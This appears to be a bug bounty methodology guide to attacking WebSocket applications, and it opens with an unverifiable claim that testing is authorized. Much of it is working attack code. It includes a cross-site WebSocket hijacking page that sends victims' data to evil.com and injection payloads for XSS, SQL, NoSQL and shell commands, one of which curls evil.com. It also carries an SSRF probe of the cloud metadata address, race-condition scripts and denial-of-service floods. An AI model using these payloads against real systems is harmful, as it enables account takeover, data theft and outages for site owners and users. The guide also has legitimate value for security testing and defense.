# WebSocket Attacks — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **WebSocket Endpoints** — `ws://` and `wss://` connections, Socket.IO (`/socket.io/`), SockJS (`/sockjs/`), SignalR (`/signalr/`), ActionCable (`/cable`)
2. **Missing Origin Validation** — Server accepts WebSocket handshake from any Origin
3. **No Per-Message Authentication** — Token validated only on handshake, not individual messages
4. **User Input in Messages** — Chat systems, real-time collaboration, live dashboards
5. **Binary Protocol Parsers** — Custom binary WebSocket protocols with parsing vulnerabilities
6. **Fallback Transports** — Long-polling, Server-Sent Events fallbacks with weaker protections
7. **Admin/Debug Channels** — WebSocket channels exposing admin functionality or debug info
8. **Inter-Service Communication** — WebSocket used for microservice messaging
9. **State Management via WS** — Application state synchronized through WebSocket (shopping carts, game state)

## Testing Methodology

### Step 1: Discover WebSocket Endpoints

```
# Check for WebSocket upgrade in network traffic
# In browser DevTools → Network → WS filter

# Common WebSocket paths:
/ws
/wss
/websocket
/socket
/socket.io/?EIO=4&transport=websocket
/sockjs/info
/signalr/negotiate
/cable
/hub
/live
/stream
/realtime
/events
/notifications
/chat
/api/ws

# Enumerate via JavaScript on page:
# Check for: new WebSocket(), io.connect(), SockJS(), $.connection
```

### Step 2: Cross-Site WebSocket Hijacking (CSWSH)

WebSocket handshake is a regular HTTP upgrade request — cookies are sent automatically.

**Test Origin validation:**
```javascript
// From attacker page (evil.com):
var ws = new WebSocket('wss://target.com/ws');
ws.onopen = function() {
  ws.send('{"action":"getProfile"}');
};
ws.onmessage = function(e) {
  // Send stolen data to attacker
  fetch('https://evil.com/steal', {
    method: 'POST',
    body: e.data
  });
};
```

**PoC HTML page:**
```html
<!DOCTYPE html>
<html>
<body>
<script>
var ws = new WebSocket('wss://target.com/ws');
var stolen = [];

ws.onopen = function() {
  // Subscribe to sensitive channels
  ws.send(JSON.stringify({subscribe: 'user.private'}));
  ws.send(JSON.stringify({action: 'getAccountInfo'}));
  ws.send(JSON.stringify({action: 'listApiKeys'}));
};

ws.onmessage = function(e) {
  stolen.push(e.data);
  // Exfiltrate every 5 messages
  if (stolen.length % 5 === 0) {
    navigator.sendBeacon('https://evil.com/steal', JSON.stringify(stolen));
  }
};

ws.onerror = function(e) {
  // Connection rejected — Origin may be validated
  document.body.innerText = 'WebSocket connection rejected (Origin validated)';
};
</script>
<p>Loading...</p>
</body>
</html>
```

**Test with different Origin headers (via Burp):**
```
# Modify WebSocket handshake:
GET /ws HTTP/1.1
Host: target.com
Origin: https://evil.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Cookie: session=VICTIM_SESSION

# If 101 Switching Protocols → Origin not validated → CSWSH possible
```

### Step 3: Injection via WebSocket Messages

**XSS through WebSocket (reflected in DOM):**
```javascript
// If WebSocket messages are rendered in HTML:
ws.send(JSON.stringify({
  message: '<img src=x onerror=alert(document.cookie)>'
}));

// If rendered via innerHTML, React dangerouslySetInnerHTML, or similar
// XSS payload executes in all connected clients (stored XSS via WebSocket)
```

**SQL Injection through WebSocket:**
```javascript
// If server processes WS messages with database queries:
ws.send(JSON.stringify({
  action: 'search',
  query: "' OR 1=1 --"
}));

ws.send(JSON.stringify({
  action: 'getUser',
  id: "1 UNION SELECT username,password FROM users--"
}));
```

**Command Injection through WebSocket:**
```javascript
// If server executes system commands from WS messages:
ws.send(JSON.stringify({
  action: 'ping',
  host: '127.0.0.1; id'
}));

ws.send(JSON.stringify({
  action: 'convert',
  filename: 'test.pdf; curl https://evil.com/$(whoami)'
}));
```

**NoSQL Injection through WebSocket:**
```javascript
ws.send(JSON.stringify({
  action: 'login',
  username: {"$gt": ""},
  password: {"$gt": ""}
}));
```

### Step 4: Authentication & Authorization Bypass

**Token not validated per-message:**
```javascript
// 1. Establish WebSocket with valid auth
// 2. After handshake, token/session expires
// 3. Continue sending messages — if still processed → stale auth

// Or: steal another user's WebSocket session ID
ws.send(JSON.stringify({
  action: 'impersonate',
  sessionId: 'other_users_ws_session_id'
}));
```

**Channel authorization bypass:**
```javascript
// Subscribe to channels you shouldn't access:
ws.send(JSON.stringify({subscribe: 'admin.notifications'}));
ws.send(JSON.stringify({subscribe: 'user.12345.private'}));  // other user's channel
ws.send(JSON.stringify({subscribe: 'internal.debug'}));

// Action on behalf of other users:
ws.send(JSON.stringify({
  action: 'sendMessage',
  userId: 'other_user_id',  // IDOR via WebSocket
  message: 'attacker-controlled'
}));
```

**IDOR via WebSocket:**
```javascript
// Access other users' data through WebSocket
ws.send(JSON.stringify({action: 'getProfile', userId: '12345'}));
ws.send(JSON.stringify({action: 'getMessages', conversationId: 'private_conv_id'}));
ws.send(JSON.stringify({action: 'getDocument', docId: 'other_users_doc'}));
```

### Step 5: Race Conditions via WebSocket

```javascript
// Rapid-fire messages for race conditions:
for (var i = 0; i < 100; i++) {
  ws.send(JSON.stringify({
    action: 'transferBalance',
    amount: 100,
    to: 'attacker'
  }));
}

// Simultaneous operations from multiple WebSocket connections:
var connections = [];
for (var i = 0; i < 10; i++) {
  var w = new WebSocket('wss://target.com/ws');
  connections.push(w);
}
// All connections send same action simultaneously
setTimeout(function() {
  connections.forEach(function(w) {
    w.send(JSON.stringify({action: 'claimReward'}));
  });
}, 1000);
```

### Step 6: WebSocket Smuggling

**HTTP/WebSocket desync:**
```
# If reverse proxy doesn't properly handle WebSocket upgrade:
# 1. Initiate WebSocket upgrade
# 2. Proxy forwards to backend
# 3. Backend rejects upgrade but proxy keeps connection open
# 4. Subsequent requests on same connection bypass proxy rules

GET /ws HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==

# If backend returns non-101 but proxy doesn't close:
# Send raw HTTP through the "WebSocket" connection
GET /admin HTTP/1.1
Host: target.com
```

**Tunnel through WebSocket for SSRF:**
```javascript
// If WebSocket server proxies connections:
ws.send(JSON.stringify({
  action: 'connect',
  host: '169.254.169.254',
  port: 80,
  path: '/latest/meta-data/'
}));
```

### Step 7: Information Disclosure

**Sensitive data in WebSocket messages:**
```javascript
// Monitor all incoming WS messages for leaks:
ws.onmessage = function(e) {
  var data = JSON.parse(e.data);
  // Check for: tokens, emails, internal IPs, stack traces, debug info
  console.log(data);
};

// Subscribe to broadcast channels:
ws.send(JSON.stringify({subscribe: 'global'}));
ws.send(JSON.stringify({subscribe: '*'}));  // wildcard subscription
ws.send(JSON.stringify({subscribe: '#'}));   // MQTT-style wildcard
```

**Error message disclosure:**
```javascript
// Send malformed messages to trigger verbose errors:
ws.send('invalid json{{{');
ws.send(JSON.stringify({action: 'nonexistent'}));
ws.send(JSON.stringify({action: 'admin.internalAction'}));
// Error responses may leak: stack traces, internal paths, database schemas
```

### Step 8: Denial of Service

```javascript
// Message flooding:
var flood = setInterval(function() {
  ws.send('A'.repeat(65536));
}, 1);

// Connection exhaustion:
var conns = [];
for (var i = 0; i < 10000; i++) {
  conns.push(new WebSocket('wss://target.com/ws'));
}

// Slowloris for WebSocket:
// Keep many connections open, send data slowly
```

## Socket.IO Specific Testing

```javascript
// Socket.IO enumeration:
// GET /socket.io/?EIO=4&transport=polling → returns session info

// Connect:
var socket = io('https://target.com');

// Listen for all events:
var original_emit = socket.onevent;
socket.onevent = function(packet) {
  console.log('Event:', packet.data);
  original_emit.call(this, packet);
};

// Emit to restricted events:
socket.emit('admin:getUsers');
socket.emit('debug:status');
socket.emit('internal:config');

// Join rooms you shouldn't access:
socket.emit('join', 'admin-room');
socket.emit('join', 'user-12345-private');
```

## Bounty Optimization

**Critical:**
- CSWSH leading to account takeover (read private data, perform actions)
- RCE/SQLi through WebSocket messages
- WebSocket smuggling bypassing WAF/proxy

**High:**
- CSWSH reading sensitive user data (PII, API keys, messages)
- IDOR via WebSocket accessing other users' data
- Authentication bypass (actions without valid session)

**Medium:**
- Stored XSS via WebSocket messages (displayed to other users)
- Race condition via WebSocket causing financial impact
- Channel authorization bypass (reading restricted channels)

**Low:**
- Information disclosure via error messages
- DoS via connection exhaustion
- Missing Origin validation without sensitive data exposure

## Common Pitfalls
- WebSocket connections DON'T follow same-origin policy — Origin validation is application responsibility
- SameSite=Strict cookies are still sent on WebSocket handshakes (they're same-site requests)
- CSRF tokens typically not used in WebSocket handshakes — Origin header is the primary defense
- Some frameworks (Socket.IO) have built-in CORS-like origin checking — test it
- Binary WebSocket frames need different testing than text frames

## References
- WebSocket cross-site hijacking research
- Socket.IO security testing patterns
- WebSocket smuggling via proxy desync
- Real-time application security patterns
